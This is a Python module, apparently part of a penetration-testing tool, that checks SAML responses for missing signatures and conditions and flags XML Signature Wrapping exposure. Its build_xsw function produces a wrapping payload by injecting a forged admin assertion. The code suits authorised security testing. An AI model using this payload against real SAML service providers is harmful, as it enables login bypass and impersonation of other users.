"""SAML security analysis (Phase 6) — assertion + signature checks.

Pure stdlib XML analysis of a SAML Response: whether it is signed, which element
is signed vs which carries the assertion (XML Signature Wrapping opportunity),
and whether the security conditions (Audience / Recipient / Destination /
NotOnOrAfter) are present. Builds an XSW candidate. Sending/replaying is done via
the normal flow with approval.
"""
from __future__ import annotations

import base64
import re
from xml.etree import ElementTree as ET


def decode_response(saml_b64: str) -> str:
    try:
        return base64.b64decode(saml_b64).decode("utf-8", "replace")
    except Exception:
        return saml_b64


def _localnames(xml: str, name: str) -> list:
    # namespace-agnostic element find
    return re.findall(rf"<[\w:]*{name}\b", xml)


def analyze(saml_xml: str) -> dict:
    issues = []
    signed = bool(_localnames(saml_xml, "Signature"))
    has_assertion = bool(_localnames(saml_xml, "Assertion"))
    # what is signed: Response vs Assertion (Reference URI points at one)
    ref = re.search(r'<[\w:]*Reference[^>]*URI="#([^"]+)"', saml_xml)
    signed_id = ref.group(1) if ref else ""

    if not signed:
        issues.append({"kind": "unsigned", "severity": "critical",
                       "detail": "SAML response is not signed — forgeable assertion"})
    for cond, name in (("Audience", "AudienceRestriction"),
                       ("Recipient", "SubjectConfirmationData Recipient"),
                       ("NotOnOrAfter", "NotOnOrAfter")):
        if cond not in saml_xml:
            issues.append({"kind": f"missing-{cond.lower()}", "severity": "medium",
                           "detail": f"missing {cond} — weakens replay/audience validation"})
    # XSW opportunity: signed element id present but assertion can be duplicated
    xsw = signed and has_assertion
    if xsw:
        issues.append({"kind": "xsw-candidate", "severity": "high",
                       "detail": "signed + assertion present → test XML Signature Wrapping "
                                 "(inject a second, attacker-controlled assertion)"})
    return {"signed": signed, "signed_id": signed_id, "has_assertion": has_assertion,
            "xsw_candidate": xsw, "issues": issues}


def build_xsw(saml_xml: str, forged_subject: str = "admin@victim.test") -> str:
    """Produce an XSW candidate: wrap the original signed assertion and add a
    forged, unsigned assertion the backend may trust if it reads the wrong one.
    (Benign PoC subject; operator reviews before any replay.)"""
    forged = (f'<saml:Assertion xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion">'
              f'<saml:Subject><saml:NameID>{forged_subject}</saml:NameID></saml:Subject>'
              f'</saml:Assertion>')
    # naive wrap: insert the forged assertion before the first existing Assertion
    m = re.search(r"<[\w:]*Assertion\b", saml_xml)
    if not m:
        return saml_xml + forged
    return saml_xml[:m.start()] + forged + saml_xml[m.start():]
